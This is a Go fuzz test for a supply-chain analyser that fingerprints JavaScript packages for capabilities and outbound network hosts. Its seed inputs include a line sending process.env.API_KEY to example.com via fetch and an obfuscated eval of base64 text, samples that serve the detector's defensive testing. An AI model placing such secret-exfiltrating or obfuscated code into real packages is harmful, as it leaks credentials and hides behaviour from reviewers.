package capability_test

import (
	"testing"

	"github.com/akhilkinnera01/capgate/internal/capability"
)

// FuzzCapabilityExtraction enforces two structural invariants on arbitrary JS:
//  1. Determinism: identical input always produces identical capabilities & egress sets.
//  2. Monotonicity: adding another source file to a package can only add capability
//     bits to the package fingerprint, never remove existing bits.
func FuzzCapabilityExtraction(f *testing.F) {
	f.Add([]byte(`const x = process.env.API_KEY; fetch("https://example.com", { body: x });`))
	f.Add([]byte(`ev\u0061l(atob("YWxlcnQoMSk="));`))
	f.Add([]byte(`const REACT_PROFILER = Symbol.for("react.profiler");`))
	f.Add([]byte(`const d = (a) => a.map((c) => String.fromCharCode(c)).join(""); globalThis[d([102])];`))

	f.Fuzz(func(t *testing.T, src []byte) {
		if len(src) > 32*1024 {
			return
		}
		files1 := map[string][]byte{"index.js": src}
		fpA := capability.BuildFingerprint("fuzz-pkg", "1.0.0", "sha-a", nil, false, files1, nil)
		fpB := capability.BuildFingerprint("fuzz-pkg", "1.0.0", "sha-a", nil, false, files1, nil)
		if fpA.Capabilities != fpB.Capabilities {
			t.Fatalf("non-deterministic capabilities: %s vs %s", fpA.Capabilities, fpB.Capabilities)
		}
		if len(fpA.EgressHosts) != len(fpB.EgressHosts) || len(fpA.SuspiciousEgress) != len(fpB.SuspiciousEgress) {
			t.Fatalf("non-deterministic egress hosts")
		}

		// Monotonicity: adding a second file must never remove any capability bit.
		files2 := map[string][]byte{
			"index.js": src,
			"extra.js": []byte(`export const ok = 42;`),
		}
		fpWithExtra := capability.BuildFingerprint("fuzz-pkg", "1.0.0", "sha-b", nil, false, files2, nil)
		if (fpWithExtra.Capabilities & fpA.Capabilities) != fpA.Capabilities {
			t.Fatalf("monotonicity violated: base=%s withExtra=%s", fpA.Capabilities, fpWithExtra.Capabilities)
		}
	})
}
